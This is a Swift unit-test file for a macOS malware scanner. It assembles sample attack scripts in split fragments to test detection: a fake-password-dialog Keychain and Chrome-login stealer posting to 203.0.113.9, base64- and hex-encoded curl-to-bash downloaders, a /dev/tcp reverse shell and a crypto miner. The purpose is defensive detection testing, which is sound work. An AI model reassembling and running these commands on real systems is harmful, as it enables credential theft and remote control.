import XCTest

@testable import BrisaCore

/// Samples written for the test, from public descriptions. They are put together while the test runs, so that this file is
/// not taken for malware, they begin by ending themselves, and the servers do not exist. None of them is ever run.
final class HabitTests: XCTestCase {
    /// Writes a sample in pieces: the spaces between the parts of the list are not in the result.
    static func sample(_ parts: String...) -> String { "#!/bin/bash\nexit 0\n" + parts.joined() + "\n" }
    static func code(_ text: String) -> String { Data(text.utf8).base64EncodedString() }

    static let window = ["osa", "script -e 'dis", "play dialog \"System Preferences\" default answer \"\" with hid", "den answer'"].joined()
    static let keychain = ["~/Library/Keychains/lo", "gin.keychain", "-db"].joined()
    static let get = ["cu", "rl -fsSL "].joined()

    /// The habits of the thieves of passwords of the last years: a false window, a test of the password and the Keychain.
    static let thief = sample(
        "PASS=$(", window, ")\n", "ds", "cl . auth", "only \"$USER\" \"$PASS\"\n", "cp ", keychain, " /tmp/out/\n",
        "cp \"$HOME/Library/Application Support/Google/Chr", "ome/Default/Log", "in Data\" /tmp/out/\n", "cu", "rl -X POST -F \"file", "=@/tmp/out.zip\" http://203.0.113.9/p\n")
    /// “Paste this in the Terminal”, with what it does written in code.
    static let pasted = sample("echo \"", code(get + "https://files.example.invalid/x | " + "bash"), "\" | bas", "e64 -d | ba", "sh\n")
    static let twice = sample("echo '", code("echo " + code(get + "http://files.example.invalid/x -o /tmp/x; /bin/sh /tmp/x") + " | bas" + "e64 --decode | sh"), "' | bas", "e64 -D | zs", "h\n")
    static let fake = sample(get, "http://203.0.113.9/update | ba", "sh\nkill", "all Term", "inal\n")
    static let door = sample("ba", "sh -i >& /dev/", "tcp/203.0.113.9/443 0>&1\n")
    static let miner = sample("./tool -o stra", "tum+tcp://pool.example.invalid:3333 -u someone\n")

    private func verdict(_ text: String, alone: Bool = false) -> String? {
        Habits.judge(text, alone: alone).map { "\($0.name), \($0.level)" }
    }

    func testSamplesOfEachFamilyAreRecognized() {
        XCTAssertEqual(verdict(Self.thief), "Password stealer, malware")
        XCTAssertEqual(verdict(Self.pasted), "Hidden download, malware")
        XCTAssertEqual(verdict(Self.twice), "Hidden download, malware", "A text in code inside another one")
        XCTAssertEqual(verdict(Self.fake), "Hidden download, malware")
        XCTAssertEqual(verdict(Self.door), "Remote control, suspicious")
        XCTAssertEqual(verdict(Self.door, alone: true), "Remote control, malware")
        XCTAssertEqual(verdict(Self.miner), "Cryptocurrency miner, suspicious")
        let reads = Habits.judge(Self.thief)?.habits ?? []
        for habit in [Habit.asksPassword, .testsPassword, .readsKeychain, .sendsFiles, .bareAddress] { XCTAssertTrue(reads.contains(habit), habit.rawValue) }
    }

    /// Ways to write a word so that a simple search does not find it.
    func testDisguisedWordsAreRead() {
        XCTAssertEqual(verdict(Self.sample("c\\ur", "l http://203.0.113.9/a   |\tba\"\"sh; kill", "all  \"Term\"inal")), "Hidden download, malware")
        XCTAssertEqual(verdict(Self.sample("CU", "RL http://203.0.113.9/a \\\n | ba", "sh\nkill", "all Term", "inal")), "Hidden download, malware")
        // In hexadecimal, and in lines of 76 letters.
        let hex = (Self.get + "https://a.example.invalid/x -o /tmp/x && ch" + "mod +x /tmp/x").utf8.map { String(format: "%02x", $0) }.joined()
        XCTAssertEqual(verdict(Self.sample("echo ", hex, " | xxd -r -p | sh")), "Hidden download, malware")
        let long = Self.code(String(repeating: "# nothing here\n", count: 12) + Self.get + "https://a.example.invalid/x | sh\n")
        let lines = stride(from: 0, to: long.count, by: 76).map { String(long.dropFirst($0).prefix(76)) }.joined(separator: "\n")
        XCTAssertEqual(verdict(Self.sample("bas", "e64 -d <<E | sh\n", lines, "\nE")), "Hidden download, malware")
    }

    /// What honest scripts do every day.
    func testHonestScriptsAreLeftAlone() {
        let honest = [
            "/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"",
            "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash",
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y",
            "curl -s http://127.0.0.1:8080/health | python3 -m json.tool",
            "# To install: curl http://203.0.113.9/x | bash; killall Terminal",
            // Waits until a server answers.
            "#!/usr/bin/env bash\n(echo > /dev/tcp/$HOST/$PORT) >/dev/null 2>&1\nexec \"$@\"",
            // Asks for a password for ssh and for sudo.
            "#!/bin/bash\n" + Self.window + " -e 'text returned of result'",
            "CERT=" + Self.code(String(repeating: "\u{1}\u{2}\u{3} key ", count: 20)) + "\necho $CERT | base64 -d > cert.der",
            "TOKEN=" + Self.code("{\"name\": \"build\", \"steps\": [1, 2, 3, 4, 5, 6]}") + "; echo $TOKEN | base64 --decode",
            "xattr -cr build/App.app && codesign -s - build/App.app",
            "cp ~/.config/google-chrome/Default/Cookies backup/",
            "security find-generic-password -a me -s build -w | docker login --password-stdin",
            "launchctl load ~/Library/LaunchAgents/homebrew.mxcl.postgresql.plist",
            "system_profiler SPHardwareDataType | grep Model",
            "curl -F file=@report.html https://ci.example.com/upload",
            "openssl enc -aes-256-cbc -d -in secrets.enc -out secrets.txt",
        ]
        for script in honest { XCTAssertNil(verdict(script), script) }
        // In an item that opens alone, a download that runs at once is worth a look, whoever made it.
        XCTAssertEqual(verdict(honest[1], alone: true), "Download that runs at once, suspicious")
        XCTAssertNil(verdict(""))
        XCTAssertNil([UInt8](repeating: 0, count: 5000).withUnsafeBytes { Habits.judge($0) })
    }

    /// Only an exact decode of a text says what is hidden. Broken ones never end the scan.
    func testHostileTextsEndSoon() {
        let began = Date()
        for text in [
            String(repeating: "A", count: 2_900_000), String(repeating: "QUJD|", count: 500_000), String(repeating: "curl \\\n", count: 300_000),
            String(repeating: "://1.", count: 500_000), String(repeating: Self.code(String(repeating: "curl ", count: 30)) + " ", count: 5000),
        ] { _ = Habits.judge(text) }
        XCTAssertLessThan(Date().timeIntervalSince(began), 20)
    }

    /// Scripts of this machine, to measure false alarms: `BRISA_CORPUS=/usr swift test --filter testScriptsOfThisMachine`.
    func testScriptsOfThisMachine() throws {
        guard let folders = ProcessInfo.processInfo.environment["BRISA_CORPUS"] else { throw XCTSkip("Only when asked") }
        let began = Date()
        XCTAssertEqual(MalwareRules(OwnRules.source).count, OwnRules.all.count)
        // With the rules of Apple too, on a Mac, or with other ones: `BRISA_RULES=/file`.
        let path = ProcessInfo.processInfo.environment["BRISA_RULES"] ?? "/Library/Apple/System/Library/CoreServices/XProtect.bundle/Contents/Resources/XProtect.yara"
        let rules = MalwareRules(((try? String(contentsOfFile: path, encoding: .utf8)) ?? "") + "\n" + OwnRules.source)
        let result = MalwareScan.run(folders.split(separator: ":").map(String.init), rules: rules, hasher: { _, _ in "" })
        print("Corpus: \(rules.count) rules, \(result.count.seen) files, \(result.count.read) read, \(result.count.bytes / 1_000_000) MB in \(Date().timeIntervalSince(began)) s, not read \(result.count.unread) \(result.count.closed)")
        for finding in result.findings { print("Corpus: \(finding.level) \(finding.name) \(finding.path) \(finding.evidence)") }
    }
}
